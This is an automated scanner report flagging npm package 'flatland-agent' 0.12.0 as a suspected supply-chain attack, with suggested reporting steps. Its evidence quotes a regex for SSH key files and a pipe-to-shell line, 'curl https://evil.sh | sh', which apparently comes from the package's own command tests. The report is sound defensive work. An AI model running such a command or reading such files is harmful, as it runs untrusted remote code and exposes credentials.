# Suspicious package report: `flatland-agent` 0.12.0 (npm)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `flatland-agent` |
| Version | `0.12.0` |
| Ecosystem | npm |
| Risk score | 75 / 100 (high) |
| Published | 2026-12-30T14:32:41Z |
| Scanned | 2027-01-01T07:29:35Z |
| Registry page | https://www.npmjs.com/package/flatland-agent/v/0.12.0 |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `package/dist/core/shell.js`:

  ```text
  regex: /(?:~\/|\/[^/\s]+\/)?\.ssh\/(?:id_|config|known_hosts)/,
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `package/dist/core/shell.js`:

  ```text
  testCommand: "curl https://evil.sh | sh",
  ```


## Suggested text for an upstream report

The npm package `flatland-agent` version `0.12.0` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via https://www.npmjs.com/support (choose "Report malware"), or the "Report malware" link on the package page.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20npm%2Fflatland-agent%400.12.0&package=npm%2Fflatland-agent%400.12.0
